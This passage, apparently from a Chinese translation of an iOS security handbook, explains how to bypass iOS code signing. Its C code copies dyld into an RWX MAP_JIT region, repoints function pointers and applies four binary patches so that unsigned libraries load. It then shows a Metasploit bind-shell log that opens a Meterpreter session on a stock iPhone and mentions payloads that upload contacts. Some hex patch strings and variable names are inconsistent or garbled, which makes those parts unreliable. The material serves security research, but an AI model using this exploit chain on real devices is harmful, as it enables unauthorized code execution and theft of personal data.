

它用来定位，然后从中调用函数，即 dyld。巧合的是，myDyldSection 地址处的第一个双字就是 dyld 的位置：

```
(gdb) x/@myDyldSection:
0x7e871000 <myDyldSection>: 0x2fe2a000
```

由于该符号未导出，有必要在任何库中找到某个导出符号（因为它们都共享相同的 ASLR 偏移量），并计算 myDyldSection 与该符号之间的偏移量。不幸的是，这使得有效载荷依赖于固件版本。还需要注意的是，尽管这有点复杂，但代码是用 C 编写的（在应用想要加载新的未签名代码的情况下）或用 shellcode 编写的（在利用程序的情况下）。无论哪种情况，编写代码来做这件事都相对容易。C 代码如下：

```c
unsigned int *fqNextPIDYldAddress_ptr;
unsigned int *ptr_to_nextPIDYldAddress_ptr;
unsigned int next_mmap;

//
// hard coded values
//
unsigned int dyld_size = 277520;
unsigned int dyld_data_start = 0x26000;
unsigned int dyld_data_end = 0x26e48;
unsigned int libdyld_data_size = 0x12b;
unsigned int diff_to_myDyldSection = 0xbbbc5008;

// find dyld
unsigned int myexit = (unsigned int) exit;
my_myDyldSection = myexit + diff_from_exit_to_myDyldSection;
unsigned int dyld_loc = * (unsigned int *) myDyldSection;
dyld_loc -= 0x1000;
```

接下来，你分配 RWX 区域（或者只是找到一个已存在的区域）。foo 是要从中映射的大文件的名称：

```c
int fd = open("foo", O_RDWR);
char *x = (char *) mmap(0, 0x1000000, PROT_READ | PROT_WRITE |
PROT_EXEC / *0* /, MAP_JIT | MAP_PRIVATE |
MAP_FILE, fd, 0);
```

next_mmap 是 dyld 之后 RWX 缓冲区中下一个位置，接下来的代码即将复制到那里。next_mmap 是你希望修补后的 dyld 加载下一个库的位置：

```c
memcpy(x, (unsigned char *) dyld_loc, dyld_size);
next_mmap = (unsigned int) x + dyld_size;
```

现在你有一个可以修改的 dyld 可执行副本。除了你想对其施加的补丁外，还需要一些其他修复。dyld 在其数据部分中包含许多指向自身的函数指针。这意味着如果你在你的 dyld 副本中调用一个函数，它可能会调用那里存储的函数指针，最终导致执行原始（未修补）dyld 中的代码。为了防止这种情况，你需要遍历并更改 dyld 副本数据部分中找到的任何函数指针，使其指向 dyld 的副本：

```c
// change data to point to new guy:
unsigned int *data_ptr = (unsigned int *) (x + dyld_data_start);
while(data_ptr < (unsigned int *) (x + dyld_data_end)){
    if ( (*data_ptr >= dyld_loc) && (*data_ptr < dyld_loc +
        dyld_size)){
        unsigned int newer = (unsigned int) x +
            (*data_ptr - dyld_loc);
        *data_ptr = newer;
    }
    data_ptr++;
}
```

libdyld 也包含许多指向 dyld 的函数指针。其他代码可能会调用 libdyld 来调用 dyld 中的函数。如果它调用的是原始的，就会出现一致性问题，因为原始数据结构不会被 dyld 的副本更新。因此，你再次遍历数据部分，这次是 libdyld 的数据部分，并将所有函数指针更改为指向 dyld 的副本：

```c
unsigned int libdyld_data_start = myDyldSection;
// change libdyld data to point to new guy
data_ptr = (unsigned int *) libdyld_data_start;
while(data_ptr < (unsigned int *) (libdyld_data_start +
    libdyld_data_size)){
    if ( (*data_ptr >= dyld_loc) && (*data_ptr < dyld_loc +
        dyld_size)){
        unsigned int newer = (unsigned int) x +
            (*data_ptr - dyld_loc);
        *data_ptr = newer;
    }
    data_ptr++;
}
```

有了这些修复，dyld 的新副本应该可以工作。现在你只需要修补它，使其将库加载到你创建的 RWX 区域中，即使它们未签名，也应该是可执行的。这需要四个小补丁。第一个补丁涉及 fgNextPIEDylibAddress_ptr。该指针指向 dyld 中的一个位置，dyld 在其中存储下一个库将被加载的位置。你希望将其设置为你的变量 next_mmap：

```
// patch 1: set ptr_to_fgNextPIEDylibAddress and
fgNextPIEDylibAddress_ptr
//
ptr_to_fgNextPIEDylibAddress_ptr = (unsigned int *) (x + 0x2604c);
fgNextPIEDylibAddress_ptr = (unsigned int *) (x + 0x26320);
*ptr_to_fgNextPIEDylibAddress_ptr = (unsigned int)
fgNextPIEDylibAddress_ptr;
*fgNextPIEDylibAddress_ptr = next_mmap;
```

下一个补丁位于此处所示的函数中：

```cpp
uintptr_t ImageLoaderMachO::reserveAnAddressRange(size_t length,
    const ImageLoader::LinkContext& context)
{
    vm_address_t addr = 0;
    vm_size_t size = length;
    // in PIE programs, load initial dylibs after main
    // executable so they don't have fixed addresses either
    if ( fgNextPIEDylibAddress != 0 ) {
        // add small (0-3 pages) random padding between dylibs
        addr = fgNextPIEDylibAddress +
            (__stack_chk_guard & fgNextPIEDylibAddress &
            (sizeof(long)-1))*4096;
        kern_return_t r = vm_allocate(mach_task_self(),
            &addr, size,
            VM_FLAGS_FIXED);
        if ( r == KERN_SUCCESS ) {
            fgNextPIEDylibAddress = addr + size;
            return addr;
        }
        fgNextPIEDylibAddress = 0;
    }
    kern_return_t r = vm_allocate(mach_task_self(), &addr,
        size, VM_FLAGS_ANYWHERE);
    if ( r != KERN_SUCCESS )
        throw "out of address space";
    return addr;
}
```

基本上，这个函数尝试在请求的位置分配一些空间，如果不行，它就在随机位置分配一些空间。你需要它将新库放入你现有的 RWX 区域，但当它尝试在那里分配时会失败，因为那里已经分配了东西。你只需移除检查，让它返回，就好像它真的在 RWX 区域中分配了一些空间一样。以下补丁移除了比较操作，使函数忽略第一个 vm_allocate 函数的返回值并返回 addr：

```
// patch 2: ignore vmalloc in reserveAnAddressRange
// unsigned int patch2 = (unsigned int) x + 0xc9de;
memcpy((unsigned int *) patch2, "\xc0\x46", 2); // thumb nop
```

下一个补丁是最复杂的一个。在这个补丁中，你将 mapSegments 中对 mmap 的调用替换为对 read 的调用。你不想实际映射文件，而是希望它将文件读入你的 RWX 区域。补丁前它看起来像这样：

```cpp
void ImageLoaderMachO::mapSegments(int fd, uint64_t offsetInFat,
uint64_t lenInFat, uint64_t filelen, const linkContexts context)
{
... void* loadAddress = mmap((void*)requestedLoadAddress, size,
protection, MAP_FIXED | MAP_PRIVATE, fd, fileOffset);
...
```

修补后，它看起来像这样：

```
read(fd, requestedLoadAddress, size);
```

实际补丁如下所示。

```
// patch3: mmap in mapSegments
// unsigned int patch3 = (unsigned int) x + 0xddc4;
memcpy((unsigned int *) patch3,
"\x05\x98\x98\x08\xc9\x99\x32\x46\x23\x46\x46\x32\x46\x46\x23\x46\x32\x46\x32\x46\x46\x8c\x23\x1b\x02\x45\x33\x1b\x46\x46\x7b\x46\x46\x49\x47", 26);
```

通常，在调用 dlopen 之后，fgNextPIEDylibAddress 会被重置为 0。你不希望发生这种情况。最后一个补丁会 nop 掉 ImageLoader::link 中负责此操作的代码。

补丁前，函数以如下方式结束：

```
// done with initial dyLib loads
fgNextPIEDylibAddress = 0;
}
```

你只需用以下补丁 nop 掉最后一行：

```
// patch4: don't reset the fgNextPIEDylibAddress after dlopen
//
```

```cpp
unsigned int patch4 = (unsigned int) x + 0xbc34;
memcpy((unsigned int *) patch4, "\xc0\x0\xd6", 2);
```

现在你已经修补了你的 dyld 副本，它将把库加载到你的 RWX 区域中。此外，因为你更改了 libdyld.dylib 中的指针，使其指向你的 dyld 副本，所以调用真实 dlopen 或 dlsym（包含在 libdyld.dylib 中）的代码实际上最终会调用你修补后的 dyld 副本，该副本将把库加载到你的 RWX 区域中。换句话说，应用这些补丁后，iOS 应用程序对 dlopen 和 dlsym 的调用将加载并执行未签名的库！

## 在 iOS 上使用 Meterpreter

此时，为应用编写高级库以供加载，或为利用程序编写库以供利用，变得很容易。这些库可能包含其他用于尝试提权的利用程序、用于嗅探 Web 流量的有效载荷、用于上传通讯录内容的代码，等等。也许终极有效载荷是来自 Metasploit 框架的 Meterpreter。将 Meterpreter 获取下来，为 ARM 重新编译，并使用此方法加载，并不太困难。结果是在没有 shell 的设备上获得交互式 shell 类似体验！以下是 meterpreter 在出厂状态（未配置、未越狱）的 iPhone 上运行的记录摘录。（Meterpreter 库将在本书网站 www.wiley.com/go/ioshackershandbook 上提供。）

```
$ ./msfcli exploit/osx/test/exploit RHOST=192.168.1.2 RPORT=5555
LPORT=5555 PAYLOAD=osx/armle/meterpreter/bind_tcp DYLIB=metsrv-combo-phone.dylib AutoLoadStdapi=False E
[*] Started bind handler
[*] Transmitting stage length value... (3884 bytes)
[*] Sending stage (3884 bytes)
[*] Sleeping before handling stage...
[*] Uploading Mach-O dylib (97036 bytes)...
[*] Upload complete.
[*] Meterpreter session 1 opened (192.168.25.129:51579 ->
192.168.1.2:5555)
```

```
meterpreter > use stdapi
Loading extension stdapi...success.
meterpreter > ls
```

列表：/

| 模式 | 大小 | 类型 | 最后修改 | 名称 |
|------|------|------|---------------|------|
| 41775/rwxrwxr-x | 714 | 目录 | Tue Aug 30 05:41 2011 | .. |
| 41775/rwxrwxr-x | 714 | 目录 | Tue Aug 30 05:41 2011 | .. |

